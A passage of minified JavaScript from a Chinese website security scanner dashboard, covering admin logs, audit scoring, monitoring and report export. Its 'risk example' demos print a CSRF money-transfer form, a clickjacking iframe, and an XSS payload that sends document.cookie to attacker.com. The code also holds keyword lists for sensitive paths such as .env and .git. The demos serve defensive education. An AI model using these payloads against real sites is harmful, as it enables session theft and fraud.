7px;border:1px solid var(--border);border-radius:10px;font-size:11px">'+k(c.status||"-")+" "+k(String(c.count||0))+"</span>"}).join(""),g=(i.by_type||[]).slice(0,5).map(function(c){return'<span style="padding:4px 7px;border:1px solid var(--border);border-radius:10px;font-size:11px">'+k(c.type||"-")+" "+k(String(c.count||0))+"</span>"}).join("");return'<div style="display:grid;grid-template-columns:repeat(3,minmax(0,1fr));gap:8px"><div style="padding:10px;background:var(--bg);border:1px solid var(--border);border-radius:2px"><small>周期扫描</small><strong style="display:block;font-size:20px;margin-top:4px">'+k(String(t.total||0))+'</strong></div><div style="padding:10px;background:var(--bg);border:1px solid var(--border);border-radius:2px"><small>发现项</small><strong style="display:block;font-size:20px;margin-top:4px">'+k(String(i.total||0))+'</strong></div><div style="padding:10px;background:var(--bg);border:1px solid var(--border);border-radius:2px"><small>失败/超时任务</small><strong style="display:block;font-size:20px;margin-top:4px">'+k(String(s.failed||0))+'</strong></div></div><div style="margin-top:10px;padding:10px;background:var(--bg);border:1px solid var(--border);border-radius:2px"><div style="font-size:12px;font-weight:600">近 '+k(String(e.period_days||30))+' 天扫描趋势</div><div style="display:flex;gap:4px;align-items:flex-end;height:82px;margin-top:6px">'+(o||'<span class="card-desc">暂无扫描数据</span>')+'</div></div><div style="display:flex;gap:6px;flex-wrap:wrap;margin-top:8px">'+(n||'<span class="card-desc">暂无风险数据</span>')+(l?'<span style="width:1px;background:var(--border)"></span>'+l:"")+(g?'<span style="width:1px;background:var(--border)"></span>'+g:"")+(u?'<span style="width:1px;background:var(--border)"></span>'+u:"")+"</div>"}function Ia(){let e={status:(document.getElementById("admin-log-status")||{}).value||"",action:(document.getElementById("admin-log-action")||{}).value||"",resource_type:(document.getElementById("admin-log-resource-type")||{}).value||"",limit:5e3};Ps(e).then(function(t){let i=new Blob([t.content],{type:"text/csv;charset=utf-8"}),s=document.createElement("a");s.href=URL.createObjectURL(i),s.download=t.filename||"audit-logs.csv",document.body.appendChild(s),s.click(),s.remove(),setTimeout(function(){URL.revokeObjectURL(s.href)},0),z("日志导出已开始")}).catch(function(t){ve(t,t.message||"日志导出失败")})}document.addEventListener("click",function(e){e.target&&e.target.id==="admin-log-filter"&&it(),e.target&&e.target.id==="admin-log-export"&&Ia(),e.target&&e.target.id==="admin-user-filter"&&it();let t=e.target&&e.target.closest("[data-admin-user-active]");t&&confirm("确认修改该账号状态吗？")&&Wn(t.dataset.adminUserActive,{is_active:t.dataset.nextActive==="1"}).then(function(i){if(!i.success)throw new Error(i.message||"操作失败");z("账号状态已更新"),it()}).catch(function(i){ve(i,i.message||"操作失败")})});document.addEventListener("change",function(e){if(e.target&&e.target.matches("[data-admin-system-role]")){let t=e.target;if(!confirm("确认将该用户角色调整为 "+t.value+" 吗？")){it();return}Wn(t.dataset.adminSystemRole,{system_role:t.value}).then(function(i){if(!i.success)throw new Error(i.message||"操作失败");z("用户角色已更新"),it()}).catch(function(i){ve(i,i.message||"操作失败"),it()})}});document.addEventListener("change",function(e){e.target&&e.target.id==="admin-log-days"&&it()});function mn(e,t){return e.length?'<div style="display:grid;gap:8px">'+e.map(function(i){let s=i[t]||"-",r=i.resource_type?i.resource_type+":"+(i.resource_id||"-"):i.recipient_masked||"",a=i.status?" · "+i.status:"";return'<div style="padding:10px;background:var(--bg);border:1px solid var(--border);border-radius:2px;font-size:12px"><strong>'+k(s)+"</strong>"+k(a)+'<div style="color:var(--text-secondary);margin-top:4px">'+k(i.username||"用户#"+(i.user_id||"匿名"))+" · "+k(r)+" · "+k(i.client_ip||"-")+" · "+k(i.created_at||"")+"</div>"+(i.error_message?'<div style="color:var(--danger);margin-top:4px">'+k(i.error_message)+"</div>":"")+"</div>"}).join("")+"</div>":'<div class="card-desc">暂无记录</div>'}typeof window<"u"&&(window.doResetPassword=function(){let e=document.getElementById("reset-password-token"),t=document.getElementById("reset-new-password"),i=document.getElementById("reset-new-password2"),s=e?e.value.trim():"",r=t?t.value.trim():"",a=i?i.value.trim():"";if(!s){z("请输入重置 令牌");return}if(!r||r.length<6){z("新密码至少 6 个字符");return}if(r!==a){z("两次密码不一致");return}ds({token:s,new_password:r}).then(function(o){o&&o.success?(z("密码重置成功，请重新登录"),_a()):z(We(o)||"密码重置失败")}).catch(function(o){z("密码重置失败："+o.message)})},window.doResendVerification=function(){cs().then(function(e){z(e&&e.message||"验证邮件已重新发送")}).catch(function(e){z("重新发送失败："+e.message)})},window.doVerifyEmailFromToken=function(){let e=document.getElementById("verify-email-token"),t=e?e.value.trim():"";if(!t){z("请输入邮箱验证 令牌");return}ps({token:t}).then(function(i){i&&i.success?z("邮箱验证成功"):z(We(i)||"邮箱验证失败")}).catch(function(i){z("邮箱验证失败："+i.message)})});typeof window<"u"&&(window.refreshAuthChallenge=window.refreshAuthChallenge||function(){});const nr=["源码","source map",".map","目录索引","目录遍历","路径遍历","敏感文件","泄露","注释","debug","backup","备份","phpinfo",".git",".env","source","map","index of","listing","xss","sql 注入","sqli","ssrf","open redirect","重定向","登录态","权限","csrf","idor","traversal","弱口令","防爆破","cookie","waf"],Ta=new Set(["path","url","snippet","body_hint","method","detected","header","value","reason","impact","limitation"]);function Ie(e){return String(e||"").toLowerCase()}function rr(e){return[e&&e.name,e&&e.title,e&&e.summary,e&&e.description,e&&e.type,e&&e.category,e&&e.evidence_text,e&&e.evidence_html,e&&e.evidence&&JSON.stringify(e.evidence)].filter(Boolean).join(" ")}function sr(e){if(!e||typeof e!="object")return!1;const t=e.evidence&&typeof e.evidence=="object"?e.evidence:null;return t?Object.keys(t).some(i=>Ta.has(i)&&t[i]!==void 0&&t[i]!==null&&String(t[i]).trim()!==""):!1}function ar(e){if(!e||typeof e!="object")return!1;const t=e.evidence&&typeof e.evidence=="object"?e.evidence:null;if(!t)return!1;const i=Object.values(t).filter(Boolean).map(s=>String(s).toLowerCase()).join(" ");return i?["sourcemappingurl","source map",".map",".env",".git",".svn",".bak","backup","dump","phpinfo","index of","directory listing","目录索引","敏感文件","源码泄露","注释","debug"].some(s=>i.includes(s)):!1}function La(e){if(!e||typeof e!="object")return"low";const t=Ie(rr(e)),i=e.evidence&&typeof e.evidence=="object"?e.evidence:null,s=Ie(e.severity),r=ar(e),a=sr(e),o=nr.some(n=>t.includes(n));return r?"high":a&&o||(s==="high"||s==="critical")&&o?"medium":i&&(Ie(i.path).includes(".env")||Ie(i.path).includes(".git")||Ie(i.path).includes(".map")||Ie(i.url).includes(".env")||Ie(i.url).includes(".git")||Ie(i.url).includes(".map"))?"high":(o&&(t.includes("source")||t.includes("泄露")||t.includes("敏感")),"low")}function Aa(e){if(!e||typeof e!="object")return!1;const t=Ie(rr(e)),i=e.evidence&&typeof e.evidence=="object"?e.evidence:null,s=Ie(e.type)||Ie(e.category),r=nr.some(n=>t.includes(n)),a=sr(e);return!!(ar(e)||a&&r||(s==="exposed"||s==="exposure"||s==="sensitive"||s==="leak")&&(r||i)||(Ie(e.name).includes("源码")||Ie(e.name).includes("敏感文件")||Ie(e.name).includes("源码泄露"))&&a)}function Ba(e){return(Array.isArray(e)?e:[]).filter(Aa).map(t=>({...t,confidence:La(t)})).sort((t,i)=>{const s={high:3,medium:2,low:1},r=(s[i.confidence]||0)-(s[t.confidence]||0);if(r!==0)return r;const a={critical:4,high:3,medium:2,low:1,info:0};return(a[i.severity]||0)-(a[t.severity]||0)})}function Oa(e){const t={high:0,medium:0,low:0};return(Array.isArray(e)?e:[]).forEach(i=>{const s=String(i&&i.confidence||"low").toLowerCase();t[s]!==void 0&&(t[s]+=1)}),t}function bn(){return["源码映射文件","目录索引与备份文件","HTML 注释与调试信息","敏感配置与暴露路径","登录态与权限控制","重定向与路径校验","弱口令与防爆破","XSS / SQL 注入 / SSRF 线索","基础安全响应头"]}function Ae(...e){return window.navigateTo(...e)}let ce=null,Ye=null,or="nginx",Se=!1,ui=1,ki=5,Mt="",ri="",Ne=!1,gt=null,Ge=null,De=null,Fe=[],Re=0,Vt=0,yn=["正在初始化扫描引擎...","DNS 域名解析中...","建立 TCP 连接...","发送 HTTP 请求...","检查响应头安全配置...","检查 HSTS 配置...","检查 CSP 内容安全策略...","检查 X-Frame-Options...","检查 X-Content-Type-Options...","检查 Referrer-Policy...","检查 Permissions-Policy...","检测 SSL/TLS 证书...","验证证书链完整性...","检查证书有效期...","扫描敏感路径...","识别登录态与重定向风险...","检查 XSS 反射与存储特征...","检查 SQL 注入错误回显...","检查 SSRF / 路径穿越线索...","检查弱口令与限流策略...","检测 /.env 文件...","检测 /.git 目录...","检测 /admin 后台...","检测 /phpinfo.php...","检测 /.DS_Store...","识别 WAF 防火墙...","检测 Cloudflare...","检测 Nginx WAF...","检测 ModSecurity...","检查 CORS 跨域配置...","检测 Cookie 安全标志...","检查服务器信息泄露...","计算安全评分...","生成建议...","生成安全报告..."],ht=!1,He=[];function lr(e){let t=document.getElementById("radar-chart-container");if(!t)return;let i=[{name:"加密传输",key:"https",score:0},{name:"安全响应头",key:"headers",score:0},{name:"信息隐藏",key:"info",score:0},{name:"Cookie安全",key:"cookie",score:0},{name:"访问控制",key:"cors",score:0}],s=e.is_https||!1,r=e.findings||[];i[0].score=s?20:0;let a=r.filter(function(b){return b.name.indexOf("缺少")===0&&b.severity==="high"}).length;i[1].score=Math.max(0,20-a*3);let o=r.some(function(b){return b.name.indexOf("信息泄露")>=0});i[2].score=o?10:20;let n=r.some(function(b){return b.name.indexOf("Cookie")>=0});i[3].score=n?10:20;let l=r.some(function(b){return b.name.indexOf("CORS")>=0});i[4].score=l?10:20;let u=150,g=150,c=110,p='<svg width="300" height="300" viewBox="0 0 300 300" style="display:block;max-width:100%">';for(let b=1;b<=5;b++){let h=c*b/5,m=[];for(let y=0;y<5;y++){let x=Math.PI*2*y/5-Math.PI/2;m.push(u+h*Math.cos(x)+","+(g+h*Math.sin(x)))}p+='<polygon points="'+m.join(" ")+'" fill="none" stroke="rgba(75,110,175,0.15)" stroke-width="1"/>'}for(let b=0;b<5;b++){let h=Math.PI*2*b/5-Math.PI/2,m=u+c*Math.cos(h),y=g+c*Math.sin(h);p+='<line x1="'+u+'" y1="'+g+'" x2="'+m+'" y2="'+y+'" stroke="rgba(75,110,175,0.2)" stroke-width="1"/>'}let v=[];for(let b=0;b<5;b++){let h=Math.PI*2*b/5-Math.PI/2,m=c*i[b].score/20;v.push(u+m*Math.cos(h)+","+(g+m*Math.sin(h)))}p+='<defs><radialGradient id="radarGrad"><stop offset="0%" stop-color="rgba(75,110,175,0.6)"/><stop offset="100%" stop-color="rgba(168,85,247,0.4)"/></radialGradient></defs>',p+='<polygon points="'+v.join(" ")+'" fill="url(#radarGrad)" stroke="#4b6eaf" stroke-width="2" style="filter:drop-shadow(0 0 8px rgba(75,110,175,0.5));transition:all 1s ease-out">',p+='<animate attributeName="opacity" from="0" to="1" dur="1s" fill="freeze"/>',p+="</polygon>";for(let b=0;b<5;b++){let h=Math.PI*2*b/5-Math.PI/2,m=c*i[b].score/20,y=u+m*Math.cos(h),x=g+m*Math.sin(h);p+='<circle cx="'+y+'" cy="'+x+'" r="4" fill="#4b6eaf" stroke="#bbbbbb" stroke-width="2"/>'}for(let b=0;b<5;b++){let h=Math.PI*2*b/5-Math.PI/2,m=u+(c+25)*Math.cos(h),y=g+(c+25)*Math.sin(h),x=Math.abs(Math.cos(h))<.2?"middle":Math.cos(h)>0?"start":"end";p+='<text x="'+m+'" y="'+y+'" text-anchor="'+x+'" font-size="12" font-weight="600" fill="var(--text-primary)" dominant-baseline="middle">'+i[b].name+"</text>",p+='<text x="'+m+'" y="'+(y+14)+'" text-anchor="'+x+'" font-size="11" font-weight="700" fill="#4b6eaf" dominant-baseline="middle">'+i[b].score+"/20</text>"}p+="</svg>",t.innerHTML=p}function Ma(e){let t=document.getElementById("attack-demo-result");t&&(t.innerHTML='<div style="background:#3c3f41;border:1px solid rgba(199,84,80,0.3);border-radius:2px;padding:14px;animation:fadeInUp 0.4s"><div style="display:flex;align-items:center;gap:8px;margin-bottom:10px"><span style="background:#dc2626;color:#fff;padding:3px 8px;border-radius:2px;font-size:11px;font-weight:700">风险示例</span><span style="font-weight:600;font-size:13px">CSRF 跨站请求伪造</span></div><div style="background:#1f2937;color:#73c990;padding:10px;border-radius:2px;font-family:monospace;font-size:12px;line-height:1.6;margin-bottom:10px"><div>// 攻击者构造的恶意页面</div><div>&lt;form action="'+k(e)+'/api/transfer" method="POST"&gt;</div><div>&nbsp;&nbsp;&lt;input name="to" value="attacker"&gt;</div><div>&nbsp;&nbsp;&lt;input name="amount" value="10000"&gt;</div><div>&lt;/form&gt;</div><div>&lt;script&gt;document.forms[0].submit();&lt;/script&gt;</div></div><div style="background:rgba(199,84,80,0.1);border-left:3px solid #c75450;padding:8px 10px;font-size:12px;color:#c75450;border-radius:2px;margin-bottom:10px"><strong>如果目标未设置 CSRF 令牌，受害者点击后资金会被转走。</strong></div><div style="background:rgba(115,201,144,0.1);border-left:3px solid #73c990;padding:8px 10px;font-size:12px;color:#73c990;border-radius:2px"><strong>修复：</strong>添加 <code style="background:#3c3f41;padding:1px 4px;border-radius:3px">SameSite=Strict</code> Cookie + CSRF 令牌 验证</div></div>')}function Ra(e){let t=document.getElementById("attack-demo-result");t&&(t.innerHTML='<div style="background:#3c3f41;border:1px solid rgba(240,167,50,0.3);border-radius:2px;padding:14px;animation:fadeInUp 0.4s"><div style="display:flex;align-items:center;gap:8px;margin-bottom:10px"><span style="background:#ea580c;color:#fff;padding:3px 8px;border-radius:2px;font-size:11px;font-weight:700">风险示例</span><span style="font-weight:600;font-size:13px">XSS 反射型注入</span></div><div style="background:#1f2937;color:#73c990;padding:10px;border-radius:2px;font-family:monospace;font-size:12px;line-height:1.6;margin-bottom:10px"><div>// 攻击 URL</div><div>'+k(e)+`/search?q=&lt;script&gt;</div><div>&nbsp;&nbsp;fetch('//attacker.com/steal?c='+document.cookie)</div><div>&nbsp;&nbsp;&lt;/script&gt;</div><div>// 受害者的 Cookie 被发送到攻击者服务器</div></div><div style="background:rgba(240,167,50,0.1);border-left:3px solid #f0a732;padding:8px 10px;font-size:12px;color:#f0a732;border-radius:2px;margin-bottom:10px"><strong>如果目标没有 CSP 策略，恶意脚本会被浏览器执行。</strong></div><div style="background:rgba(115,201,144,0.1);border-left:3px solid #73c990;padding:8px 10px;font-size:12px;color:#73c990;border-radius:2px"><strong>修复：</strong>添加 <code style="background:#3c3f41;padding:1px 4px;border-radius:3px">Content-Security-Policy</code> 头 + 输入输出转义</div></div>`)}function Fa(e){let t=document.getElementById("attack-demo-result");t&&(t.innerHTML='<div style="background:#3c3f41;border:1px solid rgba(168,85,247,0.3);border-radius:2px;padding:14px;animation:fadeInUp 0.4s"><div style="display:flex;align-items:center;gap:8px;margin-bottom:10px"><span style="background:#9333ea;color:#fff;padding:3px 8px;border-radius:2px;font-size:11px;font-weight:700">风险示例</span><span style="font-weight:600;font-size:13px">点击劫持</span></div><div style="background:#1f2937;color:#73c990;padding:10px;border-radius:2px;font-family:monospace;font-size:12px;line-height:1.6;margin-bottom:10px"><div>// 攻击者页面</div><div>&lt;iframe src="'+k(e)+'"</div><div>&nbsp;&nbsp;style="opacity:0.1;position:absolute;top:0;left:0;"&gt;</div><div>&lt;/iframe&gt;</div><div>&lt;button style="position:absolute;top:50px"&gt;点这里领奖&lt;/button&gt;</div></div><div style="background:rgba(168,85,247,0.1);border-left:3px solid #9333ea;padding:8px 10px;font-size:12px;color:#c084fc;border-radius:2px;margin-bottom:10px"><strong>用户以为点在"领奖"按钮，实际上在点击下层网站的"删除"按钮。</strong></div><div style="background:rgba(115,201,144,0.1);border-left:3px solid #73c990;padding:8px 10px;font-size:12px;color:#73c990;border-radius:2px"><strong>修复：</strong>添加 <code style="background:#3c3f41;padding:1px 4px;border-radius:3px">X-Frame-Options: DENY</code> 或 CSP frame-ancestors</div></div>')}function dr(e){let t=document.querySelector(".score-ring .score-value");if(!t)return;e=parseInt(e,10),(isNaN(e)||e<0)&&(e=0),e>100&&(e=100),gt&&(clearInterval(gt),gt=null);let i=0,s=Math.max(1,Math.floor(e/50));gt=setInterval(function(){i+=s,i>=e&&(i=e,clearInterval(gt),gt=null),t.textContent=i},20)}function Xi(){try{return(function(){try{return JSON.parse(localStorage.getItem("vs_monitors")||"[]")}catch{return[]}})()}catch{return[]}}function cr(e){try{(function(){try{localStorage.setItem("vs_monitors",JSON.stringify(e))}catch{}})()}catch{}}function Pa(){let e=document.getElementById("monitor-url-input"),t=document.getElementById("monitor-freq-select"),i=e.value.trim(),s=t.value;if(!i){z("请输入 URL");return}/^https?:\/\//i.test(i)||(i="http://"+i);let r=Xi();if(r.some(function(n){return n.url===i})){z("该 URL 已在监控列表中");return}let o={url:i,freq:s,added_at:new Date().toISOString(),last_scan:"-",score:null};fe("/api/targets",{method:"POST",body:JSON.stringify({url:i,schedule:s})}).then(function(n){return n.json()}).then(function(n){n.id&&(o.id=n.id)}).catch(function(){}),r.push(o),cr(r),e.value="",fi(),z("监控目标已添加")}function Ha(e){if(!confirm("确定要删除此监控目标吗？"))return;let t=Xi(),i=t[e];i&&i.id&&fe("/api/targets/"+i.id,{method:"DELETE"}).catch(function(){}),t.splice(e,1),cr(t),fi(),z("监控目标已删除")}function fi(){let e=document.getElementById("monitor-target-list");if(!e)return;let t=Xi();if(t.length===0){e.innerHTML='<div class="monitor-empty">暂无监控目标，请添加需要定期扫描的网站</div>';return}let i={daily:"每天",weekly:"每周",none:"不扫描"},s="";t.forEach(function(r,a){let o=r.score!==null?r.score>=75?"var(--success)":r.score>=50?"var(--warning)":"var(--danger)":"var(--text-lighter)";s+='<div class="monitor-item">',s+='<div style="flex:1;min-width:0">',s+='<div class="monitor-item-url">'+k(r.url)+"</div>",s+='<div class="monitor-item-meta">'+i[r.freq]||r.freq+" &middot; 上次扫描: "+(r.last_scan||"-")+"</div>",s+="</div>",s+='<div class="monitor-item-score" style="color:'+o+'">'+(r.score!==null?r.score:"-")+"</div>",s+='<button class="monitor-item-del" onclick="removeMonitorTarget('+a+')"></button>',s+="</div>"}),e.innerHTML=s}function ja(e){if(!ce){z("暂无扫描结果");return}let t=e||"pdf",i=t==="html"?"HTML":"PDF",s=t==="html"?"html":"pdf";z("正在生成 "+i+" 报告，请稍候...");function r(o){let n="/api/report/"+encodeURIComponent(o)+"?format="+t,l=Na(ce.url,s);t==="html"?fe(n).then(function(u){if(!u.ok)throw new Error("报告生成失败（"+u.status+")");return u.text()}).then(function(u){let g=new Blob([u],{type:"text/html;charset=utf-8"}),c=URL.createObjectURL(g),p=document.createElement("a");p.href=c,p.download=l,document.body.appendChild(p),p.click(),document.body.removeChild(p),URL.revokeObjectURL(c),z("HTML 报告已下载："+l)}).catch(function(u){z("报告下载失败: "+u.message)}):fe(n).then(function(u){if(!u.ok)throw new Error("PDF 生成失败（"+u.status+")");return u.blob()}).then(function(u){let g=URL.createObjectURL(u),c=document.createElement("a");c.href=g,c.download=l,document.body.appendChild(c),c.click(),document.body.removeChild(c),URL.revokeObjectURL(g),z("PDF 报告已下载："+l)}).catch(function(u){z("PDF 下载失败: "+u.message)})}let a=ce.scan_id;!a||isNaN(Number(a))?_t(1).then(function(o){let n=((o.data||o).history||[])[0];n&&n.id?r(n.id):z("当前结果暂不支持下载")}).catch(function(o){z("获取扫描记录失败: "+o.message)}):r(a)}function Na(e,t){return"security-report-"+((pt(e||"report")||"report").replace(/[^a-zA-Z0-9._-]+/g,"-").replace(/^-+|-+$/g,"")||"report")+"."+t}function Da(){let e=document.getElementById("report-dropdown");e&&(e.classList.toggle("show"),e.classList.contains("show")&&setTimeout(function(){document.addEventListener("click",pr)},0))}function pr(e){let t=document.querySelector(".report-download-dropdown"),i=document.getElementById("report-dropdown");t&&!t.contains(e.target)&&i&&(i.classList.remove("show"),document.removeEventListener("click",pr))}function $a(){try{return localStorage.getItem("vs_home_onboarding_seen")!=="1"}catch{return!0}}function Ua(){try{localStorage.setItem("vs_home_onboarding_seen","1")}catch{}let e=document.getElementById("home-onboarding-banner");e&&(e.style.display="none")}function qa(){let e=document.getElementById("home-onboarding-banner");e&&($a()?e.style.display="block":e.style.display="none")}function ur(){let e=document.getElementById("scan-credits-hint"),t=document.getElementById("scan-credits-value");if(!(!e||!t)){if(!le()){e.style.display="none";return}e.style.display="block",fe("/api/me/credits").then(function(i){if(!i.ok)throw new Error("credits "+i.status);return i.json()}).then(function(i){let s=i&&i.data&&typeof i.data.credits=="number"?i.data.credits:i&&typeof i.credits=="number"?i.credits:null;if(s===null){e.style.display="none";return}t.textContent=String(s)}).catch(function(){e.style.display="none"})}}function Tt(e){let t=document.getElementById("trend-range-btns");t&&(t.style.display=e?"flex":"none")}function Wa(){let e=document.getElementById("home-stats-overview");if(!le()){e&&(e.style.display="none");return}e&&(e.style.display="block"),qa(),ur(),fe("/api/dashboard").then(function(t){return t.json()}).then(function(t){let i=document.getElementById("home-stat-scan-count"),s=document.getElementById("home-stat-high-risk"),r=document.getElementById("home-stat-fixed-count"),a=document.getElementById("home-stat-score");qe(i,t.total_scans,"var(--primary)"),qe(s,t.high_risk_count,"#c75450"),qe(r,t.fixed_count,"#73c990");let o=t.recent_scans&&t.recent_scans.length>0?t.recent_scans[0].score:null;qe(a,o,typeof o=="number"?bt(o):null)}).catch(function(){!le()&&e&&(e.style.display="none")}),typeof window.loadTrendChart=="function"&&window.loadTrendChart(30)}let _i=!1,si=null;function fr(){let e=document.getElementById("audit-url");if(e&&e.value)return e.value.trim();if(ce&&ce.url)return String(ce.url).trim();let t=document.getElementById("scan-url");return t&&t.value?t.value.trim():""}function Za(){let e=document.getElementById("audit-url");if(!e)return;let t=fr();if(!t){z("当前没有可用的网址，请先在扫描页输入网址","warn");return}e.value=t,z("已填入当前网址","success")}function xn(e,t){let i=k(e.name||e.title||"审计项 "+(t+1)),s=String(e.severity||"info").toLowerCase(),r=k(e.summary||e.description||""),a=s==="critical"||s==="high"?"#c75450":s==="medium"?"#f0a732":"#73c990",o=s==="critical"?"严重":s==="high"?"高危":s==="medium"?"中危":s==="low"?"低危":"信息",n=e.confidence||"low",l="";return e.evidence&&typeof e.evidence=="object"?l=Ii(e.evidence):e.evidence_text?l='<div style="margin-top:10px;font-size:12px;color:var(--text-secondary)">'+k(e.evidence_text)+"</div>":e.evidence_html&&(l='<div style="margin-top:10px">'+e.evidence_html+"</div>"),'<div style="padding:14px 16px;border:1px solid var(--border);border-radius:2px;background:var(--bg);margin-bottom:10px"><div style="display:flex;justify-content:space-between;gap:12px;align-items:flex-start;margin-bottom:8px"><div style="font-weight:700;color:var(--text)">'+i+'</div><span style="flex:0 0 auto;padding:2px 8px;border-radius:2px;background:'+a+"20;color:"+a+';font-size:12px;font-weight:700">'+o+'</span><span style="flex:0 0 auto;padding:2px 8px;border-radius:2px;background:rgba(75,110,175,0.12);color:#4b6eaf;font-size:12px;font-weight:700">置信度 '+n+"</span></div>"+(r?'<div style="font-size:13px;line-height:1.7;color:var(--text-secondary)">'+r+"</div>":"")+l+"</div>"}async function Va(){if(_i)return;let e=document.getElementById("audit-url"),t=document.getElementById("audit-status"),i=document.getElementById("audit-result"),s=document.getElementById("audit-run-btn"),r=document.getElementById("audit-auth-check"),a=fr();if(!a){z("请输入要审计的网址","warn"),e&&e.focus();return}if(r&&!r.checked){z("请先确认已获得授权","warn");return}_i=!0,s&&(s.disabled=!0,s.textContent="审计中..."),t&&(t.textContent="正在审计 "+a+"，请稍候..."),i&&(i.innerHTML='<div style="text-align:center;padding:24px 16px;color:var(--text-secondary)">正在分析源码泄露、敏感文件与上线前基础风险...</div>');try{let o=await Wi({url:a,depth:"standard",authorized:!0}),n=Array.isArray(o.findings)?o.findings:[],l=Ba(n),u=Oa(l),g=l.filter(function(w){return w.confidence!=="low"}),c=l.filter(function(w){return w.confidence==="low"}),p=n.length,v=typeof o.score=="number"?o.score:o.score||"-",b=o.risk_level||o.risk||"未知",h=g.length>0?"发现 "+g.length+" 个较可信源码/上线相关问题":l.length>0?"发现少量建议复核项，优先人工确认":"未发现明显源码泄露迹象",m=g.slice(0,5).map(xn).join(""),y=bn().map(function(w){return'<span style="display:inline-block;margin:0 8px 8px 0;padding:3px 10px;border-radius:2px;background:rgba(75,110,175,0.12);color:#4b6eaf;font-size:12px">'+k(w)+"</span>"}).join(""),x=l.length===0?'<div style="padding:14px 16px;border:1px solid rgba(115,201,144,0.25);border-radius:2px;background:rgba(115,201,144,0.08);color:var(--text-secondary);line-height:1.7">当前扫描没有发现明显的源码泄露或上线前暴露项。建议在修复后再复测一次，并继续关注强登录态、重定向和 WAF 干扰场景。</div>':"";si={url:a,time:new Date().toISOString(),risk:b,score:v,total:p,headline:h,findings:l,trustedFindings:g,reviewFindings:c,rawFindings:n,coverage:[...bn()]},i&&(i.innerHTML='<div style="display:grid;grid-template-columns:repeat(auto-fit,minmax(160px,1fr));gap:10px;margin-bottom:14px"><div style="padding:12px 14px;border:1px solid var(--border);border-radius:2px;background:var(--bg)"><div style="font-size:12px;color:var(--text-secondary)">审计目标</div><div style="margin-top:6px;font-weight:700;word-break:break-all">'+k(a)+'</div></div><div style="padding:12px 14px;border:1px solid var(--border);border-radius:2px;background:var(--bg)"><div style="font-size:12px;color:var(--text-secondary)">风险等级</div><div style="margin-top:6px;font-weight:700">'+k(b)+'</div></div><div style="padding:12px 14px;border:1px solid var(--border);border-radius:2px;background:var(--bg)"><div style="font-size:12px;color:var(--text-secondary)">安全评分</div><div style="margin-top:6px;font-weight:700">'+k(String(v))+'</div></div><div style="padding:12px 14px;border:1px solid var(--border);border-radius:2px;background:var(--bg)"><div style="font-size:12px;color:var(--text-secondary)">问题总数</div><div style="margin-top:6px;font-weight:700">'+p+'</div></div></div><div style="display:grid;grid-template-columns:repeat(auto-fit,minmax(140px,1fr));gap:10px;margin-bottom:14px"><div style="padding:10px 12px;border:1px solid var(--border);border-radius:2px;background:var(--bg)"><div style="font-size:12px;color:var(--text-secondary)">高置信度</div><div style="margin-top:4px;font-weight:700">'+u.high+'</div></div><div style="padding:10px 12px;border:1px solid var(--border);border-radius:2px;background:var(--bg)"><div style="font-size:12px;color:var(--text-secondary)">中置信度</div><div style="margin-top:4px;font-weight:700">'+u.medium+'</div></div><div style="padding:10px 12px;border:1px solid var(--border);border-radius:2px;background:var(--bg)"><div style="font-size:12px;color:var(--text-secondary)">低置信度</div><div style="margin-top:4px;font-weight:700">'+u.low+'</div></div></div><div style="margin-bottom:14px"><div style="font-size:15px;font-weight:700;margin-bottom:8px">审计结论</div><div style="line-height:1.8;color:var(--text-secondary)">'+h+'</div></div><div style="margin-bottom:14px"><div style="font-size:13px;font-weight:700;margin-bottom:8px;color:var(--text)">覆盖范围</div>'+y+"</div>"+x+(m?'<div style="margin-top:14px"><div style="font-size:13px;font-weight:700;margin-bottom:8px;color:var(--text)">可信命中项</div>'+m+"</div>":"")+(c.length?'<div style="margin-top:14px"><div style="font-size:13px;font-weight:700;margin-bottom:8px;color:var(--text)">需复核项</div>'+c.slice(0,3).map(xn).join("")+"</div>":"")),t&&(t.textContent=g.length>0?"审计完成，已发现可信项。":l.length>0?"审计完成，发现少量建议复核项，优先人工确认。":"审计完成，未发现明显源码泄露迹象。"),z("审计完成","success")}catch(o){const n=ye(o),l=n?"登录已过期，请重新登录后再审计":"审计失败："+yt(o);si=null,t&&(t.textContent=l),i&&(i.innerHTML='<div style="padding:14px 16px;border:1px solid rgba(199,84,80,0.25);border-radius:2px;background:rgba(199,84,80,0.08);color:var(--text-secondary)">'+k(l)+"</div>"),z(l,n?"warn":"error")}finally{_i=!1,s&&(s.disabled=!(r&&r.checked),s.textContent="开始审计")}}function Ga(){if(!si){z("请先完成一次审计","warn");return}let e=si,t=document.querySelector('#page-audit .card button[onclick="downloadAuditReport()"]');t&&(t.disabled=!0,t.textContent="导出中..."),fe("/api/report/audit",{method:"POST",body:JSON.stringify({url:e.url,time:e.time,risk:e.risk,risk_level:e.risk,score:e.score,total:e.total,headline:e.headline,findings:e.findings||[],summary:{critical:(e.findings||[]).filter(function(i){return String(i.severity||"").toLowerCase()==="critical"}).length,high:(e.findings||[]).filter(function(i){return String(i.severity||"").toLowerCase()==="high"}).length,medium:(e.findings||[]).filter(function(i){return String(i.severity||"").toLowerCase()==="medium"}).length,low:(e.findings||[]).filter(function(i){return String(i.severity||"").toLowerCase()==="low"}).length,info:(e.findings||[]).filter(function(i){return!String(i.severity||"").toLowerCase()||String(i.severity||"").toLowerCase()==="info"}).length,total:e.total||(e.findings||[]).length},coverage:e.coverage||[],confidence_counts:e.confidenceCounts||{high:0,medium:0,low:0}})}).then(function(i){return i.ok?i.blob().then(function(s){let r=URL.createObjectURL(s),a=document.createElement("a");a.href=r,a.download="vuln-sentinel-audit-report.pdf",document.body.appendChild(a),a.click(),document.body.removeChild(a),URL.revokeObjectURL(r),z("审计 PDF 已下载")}):i.text().then(function(s){throw new Error(s||"HTTP "+i.status)})}).catch(function(i){ve(i,"导出失败："+yt(i))}).finally(function(){t&&(t.disabled=!1,t.textContent="导出审计报告")})}async function Xa(){let e=document.getElementById("public-report-host"),t=document.getElementById("public-report-refresh"),i=e&&e.value||"https://example.com";t&&(t.disabled=!0,t.textContent="扫描中…");let s=document.getElementById("public-report-content");s&&(s.innerHTML='<div style="height:120px;border-radius:2px;margin-top:12px;background:#3c3f41;border:1px solid #555555;display:flex;align-items:center;justify-content:center;color:#808080;font-size:13px">扫描中…</div>');try{let r=await fe("/api/public-demo-scan",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({url:i})}),a=await r.json();r.ok&&a.success?(window._lastScanId=a.scan_id||a.scanId||null,window._lastScanResult=a,Ja(a)):s&&(s.innerHTML='<div 